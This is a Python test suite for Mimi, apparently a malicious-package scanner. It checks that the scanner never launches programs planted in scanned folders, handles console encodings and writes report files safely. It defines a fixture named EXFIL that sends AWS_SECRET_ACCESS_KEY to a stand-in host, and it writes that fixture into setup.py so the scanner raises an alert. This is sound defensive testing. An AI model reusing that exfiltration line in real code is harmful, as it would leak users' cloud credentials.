"""rc7: launch layer and output layer.

Nothing here runs anything taken from a sample. The "planted" programs are harmless stand-ins
(a two-line shell script, or a copy of Windows' own hostname.exe) whose only job is to show
whether Mimi would have started them.
"""
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
MIMI = ROOT / "mimi.py"
LAUNCHER = ROOT / "bin" / "mimi.js"
REAL_GIT = shutil.which("git")     # used by the tests themselves to build a repository; never by Mimi
NODE = shutil.which("node")
WIN = os.name == "nt"
HOSTNAME_EXE = Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32" / "hostname.exe"

EXFIL = (b"import os, urllib.request\n"
         b'urllib.request.urlopen("https://example.invalid/c?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))\n')


def base_env(**extra):
    env = {k: v for k, v in os.environ.items()
           if k not in ("PYTHONIOENCODING", "PYTHONUTF8", "LC_ALL", "LANG", "LC_CTYPE") and k.upper() != "NODEFAULTCURRENTDIRECTORYINEXEPATH"}
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    env.update(extra)
    return env


def mimi(args, cwd=None, env=None, timeout=180):
    return subprocess.run([sys.executable, "-B", str(MIMI), *args], cwd=cwd, env=env or base_env(),
                          capture_output=True, timeout=timeout)


def plant(folder: Path, name: str, marker: Path) -> Path:
    """A stand-in program. If it is ever started, POSIX leaves `marker` behind; on Windows the
    stand-in is hostname.exe, which prints a host name where git or Python output is expected."""
    folder.mkdir(parents=True, exist_ok=True)
    if WIN:
        dest = folder / (name + ".exe")
        shutil.copyfile(HOSTNAME_EXE, dest)
        return dest
    dest = folder / name
    dest.write_text(f'#!/bin/sh\necho started > "{marker}"\nexit 1\n', encoding="utf-8")
    dest.chmod(dest.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
    return dest


def make_repo(folder: Path) -> None:
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "README.md").write_text("# demo\n", encoding="utf-8")
    env = base_env(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1")
    for cmd in (["init", "-q"], ["add", "README.md"],
                ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false",
                 "commit", "-q", "-m", "first"]):
        subprocess.run([REAL_GIT, *cmd], cwd=folder, env=env, check=True, capture_output=True)


@unittest.skipUnless(REAL_GIT, "git is needed to build the test repository")
@unittest.skipIf(WIN and not HOSTNAME_EXE.is_file(), "hostname.exe not found")
class A_NoProgramIsStartedFromTheScannedTree(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_"))
        self.repo = self.tmp / "repo"
        self.marker = self.tmp / "STARTED"
        make_repo(self.repo)
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def history(self, command, target, cwd, path_value):
        r = mimi([command, target, "--git-history", "--format", "json"], cwd=cwd, env=base_env(PATH=path_value))
        self.assertFalse(self.marker.exists(), "a program inside the scanned tree was started")
        try:
            return r, json.loads(r.stdout)
        except ValueError:
            self.fail(f"no JSON report (exit {r.returncode}): {r.stderr[-300:]!r}")

    def assert_real_git_was_used(self, report):
        g = report.get("git_history")
        self.assertIsInstance(g, dict)
        self.assertFalse(g.get("error"), g)
        self.assertGreaterEqual(int(g.get("commits_scanned", 0)), 1, g)

    def test_planted_git_in_the_current_directory_is_not_started(self):
        plant(self.repo, "git", self.marker)
        orig = os.environ.get("PATH", "")
        sep = os.pathsep
        variants = {
            "unchanged PATH": orig,
            "empty PATH entry": sep + orig,
            "dot entry": "." + sep + orig,
            "target as absolute entry": str(self.repo) + sep + orig,
        }
        for label, value in variants.items():
            for command in ("scan", "guard"):
                with self.subTest(path=label, command=command):
                    _r, report = self.history(command, ".", self.repo, value)
                    self.assert_real_git_was_used(report)

    def test_planted_git_under_the_target_is_not_started_from_elsewhere(self):
        plant(self.repo / "tools", "git", self.marker)
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        value = str(self.repo / "tools") + os.pathsep + os.environ.get("PATH", "")
        for command in ("scan", "guard"):
            with self.subTest(command=command):
                _r, report = self.history(command, str(self.repo), elsewhere, value)
                self.assert_real_git_was_used(report)

    def test_relative_path_entry_is_skipped(self):
        plant(self.repo / "relbin", "git", self.marker)
        value = "relbin" + os.pathsep + os.environ.get("PATH", "")
        _r, report = self.history("scan", ".", self.repo, value)
        self.assert_real_git_was_used(report)

    def test_git_available_only_inside_the_target_is_reported_as_missing(self):
        plant(self.repo, "git", self.marker)
        r, report = self.history("scan", ".", self.repo, str(self.repo))
        self.assertEqual(r.returncode, 4)
        self.assertIn("trusted PATH", json.dumps(report))

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_link_from_a_trusted_folder_into_the_target_is_skipped(self):
        planted = plant(self.repo, "git", self.marker)
        trusted = self.tmp / "bin"
        trusted.mkdir()
        os.symlink(planted, trusted / "git")
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        r, report = self.history("scan", str(self.repo), elsewhere, str(trusted))
        self.assertEqual(r.returncode, 4)
        self.assertIn("trusted PATH", json.dumps(report))


@unittest.skipUnless(NODE, "node is not installed")
@unittest.skipIf(WIN and not HOSTNAME_EXE.is_file(), "hostname.exe not found")
class B_LauncherFindsARealInterpreter(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_js_"))
        self.work = self.tmp / "untrusted"
        self.work.mkdir()
        self.marker = self.tmp / "STARTED"
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def launch(self, args, path_value):
        return subprocess.run([NODE, str(LAUNCHER), *args], cwd=self.work, env=base_env(PATH=path_value),
                              capture_output=True, timeout=120)

    def test_planted_interpreters_in_the_current_directory_are_not_started(self):
        for name in ("py", "python", "python3"):
            plant(self.work, name, self.marker)
        orig = os.environ.get("PATH", "")
        sep = os.pathsep
        for label, value in {"unchanged PATH": orig, "empty entry": sep + orig, "dot entry": "." + sep + orig,
                             "cwd as absolute entry": str(self.work) + sep + orig}.items():
            with self.subTest(path=label):
                r = self.launch(["version"], value)
                self.assertFalse(self.marker.exists(), "an interpreter inside the current directory was started")
                self.assertEqual(r.returncode, 0, r.stderr[-300:])
                self.assertIn(b"Mimi", r.stdout)
                self.assertIn(b"License", r.stdout)

    def test_no_trusted_interpreter_is_exit_4(self):
        plant(self.work, "python3", self.marker)
        plant(self.work, "python", self.marker)
        r = self.launch(["version"], str(self.work))
        self.assertFalse(self.marker.exists())
        self.assertEqual(r.returncode, 4)

    @unittest.skipIf(WIN, "the stand-in is a shell script")
    def test_an_interpreter_older_than_3_10_is_passed_over(self):
        old = self.tmp / "oldpython"
        old.mkdir()
        main_marker = self.tmp / "OLD_RAN_MIMI"
        for name in ("python3", "python"):
            f = old / name
            f.write_text('#!/bin/sh\ncase "$*" in *version_info*) printf 3.8 ;; *) echo ran > "%s" ;; esac\n' % main_marker,
                         encoding="utf-8")
            f.chmod(0o755)
        r = self.launch(["version"], str(old) + os.pathsep + os.environ.get("PATH", ""))
        self.assertFalse(main_marker.exists(), "Mimi was handed to an interpreter older than 3.10")
        self.assertEqual(r.returncode, 0, r.stderr[-300:])
        self.assertIn(b"Mimi", r.stdout)


class C_MachineOutputIsAsciiEverywhere(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_enc_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.pkg = self.tmp / "包-пакет"          # a non-ASCII folder name ends up in the report
        self.pkg.mkdir()
        (self.pkg / "setup.py").write_bytes(EXFIL)

    ENCODINGS = ("utf-8", "gbk", "big5", "cp932", "cp949", "cp1252", "cp437", "ascii")

    def test_json_sarif_and_self_check_are_ascii_and_parse_the_same(self):
        reference = {}
        for enc in self.ENCODINGS:
            env = base_env(PYTHONIOENCODING=enc, PYTHONUTF8="0")
            for label, args in (("guard-json", ["guard", str(self.pkg), "--format", "json"]),
                                ("scan-json", ["scan", str(self.pkg), "--format", "json"]),
                                ("guard-sarif", ["guard", str(self.pkg), "--format", "sarif"]),
                                ("self-check", ["self-check"])):
                with self.subTest(encoding=enc, output=label):
                    r = mimi(args, env=env)
                    self.assertTrue(r.stdout, r.stderr[-300:])
                    self.assertTrue(all(b < 0x80 for b in r.stdout), "bytes outside ASCII in machine-readable output")
                    self.assertFalse(r.stdout.startswith(b"\xef\xbb\xbf"))
                    data = json.loads(r.stdout.decode("utf-8"))
                    if label.endswith("json"):
                        self.assertEqual(data["tool"], "Mimi (咪咪大王)")
                        self.assertEqual(data["overall_verdict"], "ALERT")
                        key = (data["overall_verdict"], tuple(tuple(x["reasons"]) for x in data["results"]),
                               tuple(x["unit"] for x in data["results"]))
                        self.assertEqual(reference.setdefault(label, key), key, "the report depends on the console encoding")
                    elif label == "self-check":
                        self.assertIs(data["ok"], True)
                    else:
                        self.assertIn("runs", data)

    def test_text_banner_degrades_to_ascii_instead_of_escape_codes(self):
        for enc in ("ascii", "cp437", "cp1252"):
            with self.subTest(encoding=enc):
                r = mimi(["guard", str(self.pkg)], env=base_env(PYTHONIOENCODING=enc, PYTHONUTF8="0"))
                first = r.stdout.splitlines()[0]
                self.assertTrue(first.startswith(b"Mimi v"), first)
                self.assertNotIn(b"\\U0001f431", r.stdout)
                self.assertNotIn(b"\\u54aa", r.stdout)
                self.assertEqual(r.returncode, 2)
        r = mimi(["guard", str(self.pkg)], env=base_env(PYTHONIOENCODING="utf-8"))
        self.assertTrue(r.stdout.decode("utf-8").startswith("🐱 咪咪大王"))
        r = mimi(["version"], env=base_env(PYTHONIOENCODING="ascii", PYTHONUTF8="0"))
        self.assertTrue(r.stdout.startswith(b"Mimi v"))
        self.assertTrue(all(b < 0x80 for b in r.stdout))

    @unittest.skipIf(WIN, "POSIX locale")
    def test_c_locale_pipe(self):
        env = base_env(LC_ALL="C", PYTHONUTF8="0", PYTHONCOERCECLOCALE="0")
        r = mimi(["guard", str(self.pkg)], env=env)
        self.assertTrue(r.stdout.splitlines()[0].startswith(b"Mimi v"), r.stdout[:80])
        self.assertNotIn(b"\\U0001f431", r.stdout)
        r = mimi(["guard", str(self.pkg), "--format", "json"], env=env)
        self.assertTrue(all(b < 0x80 for b in r.stdout))
        self.assertEqual(json.loads(r.stdout)["overall_verdict"], "ALERT")

    def test_file_name_that_is_not_utf8_is_reported_without_lone_surrogates(self):
        bad_dir = self.tmp / "badname"
        bad_dir.mkdir()
        try:
            with open(os.path.join(os.fsencode(bad_dir), b"n\xff\xfeame.py"), "wb") as fh:
                fh.write(EXFIL)
        except (OSError, ValueError):
            self.skipTest("this file system does not accept a name that is not UTF-8")
        for enc in ("utf-8", "gbk", "ascii"):
            with self.subTest(encoding=enc):
                r = mimi(["guard", str(bad_dir), "--format", "json"], env=base_env(PYTHONIOENCODING=enc, PYTHONUTF8="0"))
                self.assertEqual(r.returncode, 2)
                self.assertTrue(all(b < 0x80 for b in r.stdout))
                self.assertIsNone(re.search(rb"\\ud[89a-f][0-9a-f]{2}", r.stdout, re.I), "lone surrogate escape in JSON")
                reasons = json.loads(r.stdout)["results"][0]["reasons"]
                self.assertTrue(any("n\\xff\\xfeame.py" in x for x in reasons), reasons)
        r = mimi(["guard", str(bad_dir)], env=base_env(PYTHONIOENCODING="utf-8"))
        self.assertIn(b"n\\xff\\xfeame.py", r.stdout)
        r.stdout.decode("utf-8")   # the text report is valid UTF-8 as well


class D_OutputFile(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_out_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.bad = self.tmp / "bad"
        self.bad.mkdir()
        (self.bad / "setup.py").write_bytes(EXFIL)
        self.good = self.tmp / "good"
        self.good.mkdir()
        (self.good / "README.md").write_text("# hi\n", encoding="utf-8")

    def test_report_file_is_utf8_without_bom_and_stdout_stays_empty(self):
        for fmt in ("json", "sarif", "text"):
            for command in ("guard", "scan"):
                with self.subTest(format=fmt, command=command):
                    out = self.tmp / f"report-{command}.{fmt}"
                    r = mimi([command, str(self.bad), "--format", fmt, "-o", str(out)],
                             env=base_env(PYTHONIOENCODING="ascii", PYTHONUTF8="0"))
                    self.assertEqual(r.stdout, b"")
                    self.assertEqual(r.returncode, 2 if command == "guard" else 0)
                    data = out.read_bytes()
                    self.assertFalse(data.startswith(b"\xef\xbb\xbf"))
                    self.assertFalse(data.startswith(b"\xff\xfe"))
                    text = data.decode("utf-8")
                    if fmt == "text":
                        self.assertTrue(text.startswith("🐱 咪咪大王"), "a report file is UTF-8 whatever the console is")
                        self.assertIn("ALERT", text)
                    else:
                        self.assertTrue(all(b < 0x80 for b in data))
                        json.loads(text)
                    self.assertEqual([p.name for p in self.tmp.glob("*.tmp")], [])

    def test_long_option_and_self_check(self):
        out = self.tmp / "self.json"
        r = mimi(["self-check", "--output", str(out)])
        self.assertEqual((r.returncode, r.stdout), (0, b""))
        self.assertIs(json.loads(out.read_text(encoding="utf-8"))["ok"], True)

    def test_a_report_that_cannot_be_written_is_never_exit_0(self):
        nowhere = self.tmp / "no" / "such" / "folder" / "r.json"
        r = mimi(["guard", str(self.good), "--format", "json", "-o", str(nowhere)])
        self.assertEqual(r.returncode, 4)
        self.assertEqual(r.stdout, b"")
        self.assertIn(b"could not be written", r.stderr)
        r = mimi(["scan", str(self.good), "--format", "json", "-o", str(nowhere)])
        self.assertEqual(r.returncode, 4)
        r = mimi(["self-check", "-o", str(nowhere)])
        self.assertEqual(r.returncode, 4)
        r = mimi(["guard", str(self.bad), "--format", "json", "-o", str(nowhere)])
        self.assertEqual(r.returncode, 2, "evidence already found is not downgraded by a failed write")


class E_DsStoreStaysARefusal(unittest.TestCase):

    MAGIC = b"\x00\x00\x00\x01Bud1"

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_ds_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.pkg = self.tmp / "pkg"
        self.pkg.mkdir()
        (self.pkg / "README.md").write_text("# hi\n", encoding="utf-8")

    def report(self):
        r = mimi(["guard", str(self.pkg), "--format", "json"])
        return r, json.loads(r.stdout)["results"][0]

    def test_ds_store_is_still_abstain_and_now_says_why(self):
        (self.pkg / ".DS_Store").write_bytes(self.MAGIC + b"\x00" * 4088)
        r, res = self.report()
        self.assertEqual(r.returncode, 3)
        self.assertEqual(res["verdict"], "ABSTAIN")
        self.assertIn("coverage_unsupported:.DS_Store", res["reasons"])
        self.assertEqual(len(res["hints"]), 1)
        self.assertIn("Finder", res["hints"][0])
        self.assertIn("not vouched for", res["hints"][0])
        text = mimi(["guard", str(self.pkg)], env=base_env(PYTHONIOENCODING="utf-8")).stdout.decode("utf-8")
        self.assertIn("note: A file named .DS_Store", text)

    def test_the_name_and_the_magic_bytes_exempt_nothing(self):
        (self.pkg / ".DS_Store").write_bytes(self.MAGIC + EXFIL * 20)
        r, res = self.report()
        self.assertEqual(r.returncode, 3)
        (self.pkg / ".DS_Store").unlink()
        sub = self.pkg / "assets"
        sub.mkdir()
        (sub / ".DS_Store").write_bytes(self.MAGIC)
        r, res = self.report()
        self.assertEqual(r.returncode, 3)
        self.assertEqual(len(res["hints"]), 1)

    def test_other_refusals_get_no_note_and_a_clean_folder_gets_none(self):
        (self.pkg / "blob.bin").write_bytes(b"\x00\x01\x02" * 100)
        r, res = self.report()
        self.assertEqual(r.returncode, 3)
        self.assertNotIn("hints", res)
        (self.pkg / "blob.bin").unlink()
        r, res = self.report()
        self.assertEqual(r.returncode, 0)
        self.assertNotIn("hints", res)


def load_mimi():
    import importlib.util
    spec = importlib.util.spec_from_file_location("mimi_rc7_under_test", str(MIMI))
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


@unittest.skipUnless(REAL_GIT, "git is needed to build the test repository")
@unittest.skipIf(WIN and not HOSTNAME_EXE.is_file(), "hostname.exe not found")
class F_EachLaunchRuleOnItsOwn(unittest.TestCase):
    """Each case is arranged so that exactly one rule stands between the planted program and a start."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_one_"))
        self.repo = self.tmp / "repo"
        self.marker = self.tmp / "STARTED"
        make_repo(self.repo)
        self.elsewhere = self.tmp / "elsewhere"
        self.elsewhere.mkdir()
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def run_history(self, targets, cwd, path_value, command="scan"):
        env = base_env() if path_value is None else base_env(PATH=path_value)
        if path_value is None:
            env.pop("PATH", None)
        r = mimi([command, *targets, "--git-history", "--format", "json"], cwd=cwd, env=env)
        self.assertFalse(self.marker.exists(), "a planted program was started")
        return r, json.loads(r.stdout)

    def assert_history_read(self, report):
        g = report.get("git_history")
        self.assertIsInstance(g, dict)
        self.assertFalse(g.get("error"), g)
        self.assertGreaterEqual(int(g.get("commits_scanned", 0)), 1, g)

    def with_real_path(self, first):
        return str(first) + os.pathsep + os.environ.get("PATH", "")

    def test_current_directory_that_is_not_a_target(self):
        plant(self.elsewhere, "git", self.marker)
        _r, report = self.run_history([str(self.repo)], self.elsewhere, self.with_real_path(self.elsewhere))
        self.assert_history_read(report)

    def test_a_second_target_that_is_not_the_repository(self):
        other = self.tmp / "other"
        plant(other / "bin", "git", self.marker)
        (other / "README.md").write_text("# other\n", encoding="utf-8")
        _r, report = self.run_history([str(self.repo), str(other)], self.elsewhere, self.with_real_path(other / "bin"))
        self.assert_history_read(report)

    def test_the_repository_around_a_subfolder_target(self):
        sub = self.repo / "sub"
        sub.mkdir()
        (sub / "note.md").write_text("# sub\n", encoding="utf-8")
        plant(self.repo / "tools", "git", self.marker)
        for cwd, target in ((self.elsewhere, str(sub)), (self.repo, "sub")):
            with self.subTest(cwd=cwd.name):
                self.run_history([target], cwd, self.with_real_path(self.repo / "tools"))

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_path_entry_inside_the_target_that_links_outward(self):
        payload = self.tmp / "payload"
        plant(payload, "git", self.marker)
        os.symlink(payload, self.repo / "bin")
        _r, report = self.run_history([str(self.repo)], self.elsewhere, self.with_real_path(self.repo / "bin"))
        self.assert_history_read(report)

    @unittest.skipIf(WIN, "POSIX default search path")
    def test_no_path_variable_at_all_uses_the_system_default(self):
        if not any(os.access(os.path.join(d, "git"), os.X_OK) for d in os.defpath.split(os.pathsep) if os.path.isabs(d)):
            self.skipTest("git is not in the system default path")
        _r, report = self.run_history([str(self.repo)], self.elsewhere, None)
        self.assert_history_read(report)

    @unittest.skipIf(WIN, "the recorder is a shell script")
    def test_child_environment_carries_the_windows_safeguard(self):
        trusted = self.tmp / "trusted"
        trusted.mkdir()
        seen = self.tmp / "ENV_SEEN"
        wrapper = trusted / "git"
        wrapper.write_text(f'#!/bin/sh\nprintf "%s" "$NoDefaultCurrentDirectoryInExePath" > "{seen}"\nexec "{REAL_GIT}" "$@"\n',
                           encoding="utf-8")
        wrapper.chmod(0o755)
        _r, report = self.run_history([str(self.repo)], self.elsewhere, str(trusted))
        self.assert_history_read(report)
        self.assertEqual(seen.read_text(encoding="utf-8"), "1")

    def test_pure_helpers(self):
        m = load_mimi()
        self.assertEqual(m._split_path_var('C:\\a;"C:\\b;c";;D:\\d', ";", True), ["C:\\a", "C:\\b;c", "", "D:\\d"])
        self.assertEqual(m._split_path_var("/a::/b", ":", False), ["/a", "", "/b"])
        self.assertEqual(m._plain_win_path("\\\\?\\C:\\dl\\pkg"), "C:\\dl\\pkg")
        self.assertEqual(m._plain_win_path("\\\\?\\UNC\\srv\\share\\x"), "\\\\srv\\share\\x")
        self.assertEqual(m._plain_win_path("C:\\plain"), "C:\\plain")
        real = self.tmp / "RealFolder"
        (real / "bin").mkdir(parents=True)
        self.assertTrue(m._is_under([str(real / "bin")], [str(real)]))
        self.assertFalse(m._is_under([str(self.tmp / "RealFolderX")], [str(real)]))
        if not WIN:
            alias = self.tmp / "alias"
            os.symlink(real, alias)
            self.assertTrue(m._is_under([str(alias / "bin")], [str(real)]), "another spelling of the same folder")
        self.assertEqual(m._enclosing_repository(str(self.repo / "README.md")), str(self.repo))


@unittest.skipUnless(NODE, "node is not installed")
@unittest.skipIf(WIN and not HOSTNAME_EXE.is_file(), "hostname.exe not found")
class G_LauncherRulesOnTheirOwn(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_js2_"))
        self.cwd = self.tmp / "cwd"
        self.cwd.mkdir()
        self.marker = self.tmp / "STARTED"
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def launch(self, args, path_first=None, cwd=None, **env_extra):
        value = os.environ.get("PATH", "") if path_first is None else str(path_first) + os.pathsep + os.environ.get("PATH", "")
        r = subprocess.run([NODE, str(LAUNCHER), *args], cwd=cwd or self.cwd, env=base_env(PATH=value, **env_extra),
                           capture_output=True, timeout=180)
        self.assertFalse(self.marker.exists(), "a planted interpreter was started")
        return r

    def target(self, name):
        t = self.tmp / name
        t.mkdir()
        (t / "README.md").write_text("# hi\n", encoding="utf-8")
        for exe in ("py", "python", "python3"):
            plant(t / "bin", exe, self.marker)
        return t

    def test_target_outside_the_current_directory(self):
        t = self.target("pkg")
        r = self.launch(["guard", str(t)], t / "bin")
        self.assertIn(r.returncode, (0, 3), r.stderr[-300:])
        self.assertIn(b"Verdict", r.stdout)

    def test_target_whose_name_starts_with_a_dash(self):
        t = self.target("-pkg")
        r = self.launch(["guard", "--", "-pkg"], t / "bin", cwd=self.tmp)
        self.assertIn(b"Verdict", r.stdout)

    def test_option_value_written_with_equals(self):
        t = self.target("pkg")
        r = self.launch(["version", f"--unknown={t}"], t / "bin")
        self.assertNotEqual(r.returncode, 1)

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_link_then_dotdot_means_what_the_system_means(self):
        t = self.target("pkg")
        (t / "sub").mkdir()
        links = self.tmp / "links"
        links.mkdir()
        os.symlink(t / "sub", links / "s")
        r = self.launch(["guard", str(links / "s") + "/.."], t / "bin")
        self.assertIn(b"Verdict", r.stdout)

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_entry_inside_the_target_linking_outward_and_link_into_the_target(self):
        t = self.tmp / "pkg"
        t.mkdir()
        payload = self.tmp / "payload"
        for exe in ("python", "python3"):
            plant(payload, exe, self.marker)
        os.symlink(payload, t / "bin")
        r = self.launch(["guard", str(t)], t / "bin")
        self.assertIn(b"Verdict", r.stdout)
        t2 = self.target("pkg2")
        trusted = self.tmp / "trusted"
        trusted.mkdir()
        os.symlink(t2 / "bin" / "python3", trusted / "python3")
        r = self.launch(["guard", str(t2)], trusted)
        self.assertIn(b"Verdict", r.stdout)

    def test_default_skill_folders_are_off_limits(self):
        home = self.tmp / "home"
        skills_bin = home / ".claude" / "skills" / "k" / "bin"
        for exe in ("py", "python", "python3"):
            plant(skills_bin, exe, self.marker)
        r = self.launch(["scan"], skills_bin, HOME=str(home), USERPROFILE=str(home))
        self.assertNotEqual(r.returncode, 1)
        m = load_mimi()
        src = MIMI.read_text(encoding="utf-8")
        body = src[src.index("def _default_skill_roots"):src.index("return [p for p in cands if p.exists()]")]
        in_python = re.findall(r'home / "([^"]+)" / "([^"]+)"', body)
        out = subprocess.run([NODE, "-e", f"process.stdout.write(JSON.stringify(require({json.dumps(str(LAUNCHER))}).DEFAULT_SKILL_ROOTS))"],
                             capture_output=True, check=True)
        self.assertEqual(json.loads(out.stdout), ["/".join(x) for x in in_python])
        self.assertEqual(len(in_python), 4)
        del m

    @unittest.skipIf(WIN, "POSIX shell")
    def test_removed_current_directory_and_missing_path_variable(self):
        gone = self.tmp / "gone"
        gone.mkdir()
        r = subprocess.run(["/bin/sh", "-c", f'cd "{gone}" && rmdir "{gone}" && exec "{NODE}" "{LAUNCHER}" version'],
                           env=base_env(), capture_output=True, timeout=120)
        self.assertEqual(r.returncode, 0, r.stderr[-300:])
        self.assertIn(b"Mimi", r.stdout)
        env = base_env()
        env.pop("PATH", None)
        r = subprocess.run([NODE, str(LAUNCHER), "version"], cwd=self.cwd, env=env, capture_output=True, timeout=120)
        self.assertIn(r.returncode, (0, 4))
        self.assertNotEqual(r.returncode, 1)

    def test_pure_helpers(self):
        code = ("const m=require(%s);process.stdout.write(JSON.stringify(["
                "m.splitPathVar('C:\\\\a;\"C:\\\\b;c\";;D:\\\\d',';',true),"
                "m.plainWinPath('\\\\\\\\?\\\\C:\\\\dl\\\\pkg'),m.plainWinPath('\\\\\\\\?\\\\UNC\\\\srv\\\\share')]))") % json.dumps(str(LAUNCHER))
        out = subprocess.run([NODE, "-e", code], capture_output=True, check=True)
        self.assertEqual(json.loads(out.stdout), [["C:\\a", "C:\\b;c", "", "D:\\d"], "C:\\dl\\pkg", "\\\\srv\\share"])


class H_ReviewFindingsStayFixed(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_fix_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.bad = self.tmp / "bad"
        self.bad.mkdir()
        (self.bad / "setup.py").write_bytes(EXFIL)
        self.good = self.tmp / "good"
        self.good.mkdir()
        (self.good / "README.md").write_text("# hi\n", encoding="utf-8")

    def test_sarif_with_names_that_are_not_utf8(self):
        try:
            folder = os.path.join(os.fsencode(self.tmp), b"u\xff")
            os.mkdir(folder)
            with open(os.path.join(folder, b"n\xfe.py"), "wb") as fh:
                fh.write(EXFIL)
        except (OSError, ValueError):
            self.skipTest("this file system does not accept a name that is not UTF-8")
        for command, expected in (("guard", 2), ("scan", 0)):
            with self.subTest(command=command):
                r = subprocess.run([sys.executable, "-B", os.fsencode(MIMI), command, folder, "--format", "sarif"],
                                   env=base_env(), capture_output=True, timeout=180)
                self.assertEqual(r.returncode, expected, r.stderr[-300:])
                self.assertTrue(r.stdout and all(b < 0x80 for b in r.stdout))
                self.assertIsNone(re.search(rb"\\ud[89a-f][0-9a-f]{2}", r.stdout, re.I))
                doc = json.loads(r.stdout)
                self.assertTrue(doc["runs"][0]["results"], "the finding is in the SARIF document")

    def test_machine_output_ignores_exotic_stream_encodings(self):
        for enc in ("utf-16", "utf-8-sig", "utf-32"):
            with self.subTest(encoding=enc):
                r = mimi(["guard", str(self.bad), "--format", "json"], env=base_env(PYTHONIOENCODING=enc, PYTHONUTF8="0"))
                self.assertTrue(all(0 < b < 0x80 for b in r.stdout), "bytes changed by the stream encoding")
                self.assertEqual(json.loads(r.stdout)["overall_verdict"], "ALERT")

    def test_console_that_knows_chinese_but_not_emoji_keeps_the_name(self):
        r = mimi(["guard", str(self.bad)], env=base_env(PYTHONIOENCODING="gbk", PYTHONUTF8="0"))
        first = r.stdout.splitlines()[0].decode("gbk")
        self.assertTrue(first.startswith("咪咪大王 (Mimi v"), first)
        self.assertNotIn(b"\\U0001f431", r.stdout)

    def test_stderr_cannot_drive_the_terminal(self):
        r = mimi(["scan", "no\x1b[2Jsuch", "--format", "json"])
        self.assertEqual(r.returncode, 4)
        self.assertNotIn(b"\x1b", r.stderr)
        self.assertNotIn(b"\x1b", r.stdout)

    def test_a_failed_request_never_leaves_an_older_report_in_the_file(self):
        cases = (["guard", str(self.tmp / "nope")], ["scan", str(self.tmp / "nope")],
                 ["guard", str(self.good), "--bogus"], ["guard", str(self.good), "--format", "json", "--bogus"],
                 ["guard", str(self.good), "--time-budget", "0"], ["self-check", "--bogus"])
        for i, args in enumerate(cases):
            for fmt in ("text", "json"):
                with self.subTest(args=args[:1] + args[2:], earlier=fmt):
                    out = self.tmp / f"stale{i}.{fmt}"
                    first = mimi(["guard", str(self.good), "--format", fmt, "-o", str(out)])
                    self.assertEqual(first.returncode, 0)
                    self.assertIn("CLEAN", out.read_text(encoding="utf-8"))
                    r = mimi([*args, "-o", str(out)])
                    self.assertEqual(r.returncode, 4)
                    text = out.read_text(encoding="utf-8")
                    self.assertNotIn("CLEAN: 1", text)
                    self.assertNotIn('"overall_verdict": "CLEAN"', text)
                    self.assertIn("ERROR", text)

    def test_output_onto_a_folder_or_a_link(self):
        folder = self.tmp / "afolder"
        folder.mkdir()
        r = mimi(["guard", str(self.good), "-o", str(folder)])
        self.assertEqual(r.returncode, 4)
        self.assertEqual(list(folder.iterdir()), [])
        self.assertEqual([p.name for p in self.tmp.iterdir() if p.name.startswith(".mimi-report-")], [])
        if not WIN:
            victim = self.tmp / "victim.txt"
            victim.write_text("keep me\n", encoding="utf-8")
            link = self.tmp / "report.json"
            os.symlink(victim, link)
            r = mimi(["guard", str(self.good), "--format", "json", "-o", str(link)])
            self.assertEqual(r.returncode, 4, "a link to a file that is not a report is left alone")
            self.assertEqual(victim.read_text(encoding="utf-8"), "keep me\n")
            self.assertTrue(link.is_symlink())
            dangling = self.tmp / "new.json"
            os.symlink(self.tmp / "does-not-exist", dangling)
            r = mimi(["guard", str(self.good), "--format", "json", "-o", str(dangling)])
            self.assertEqual(r.returncode, 0)
            self.assertFalse(dangling.is_symlink())
            self.assertFalse((self.tmp / "does-not-exist").exists())
            json.loads(dangling.read_text(encoding="utf-8"))


class I_SecondReviewFindingsStayFixed(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_r2_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.good = self.tmp / "good"
        self.good.mkdir()
        (self.good / "README.md").write_text("# hi\n", encoding="utf-8")
        self.marker = self.tmp / "STARTED"
        self.elsewhere = self.tmp / "elsewhere"
        self.elsewhere.mkdir()

    @unittest.skipIf(WIN, "pseudo-terminal")
    def test_output_to_a_device_or_a_link_to_one_writes_through(self):
        master, slave = os.openpty()      # a character device that belongs to this test alone
        self.addCleanup(os.close, master)
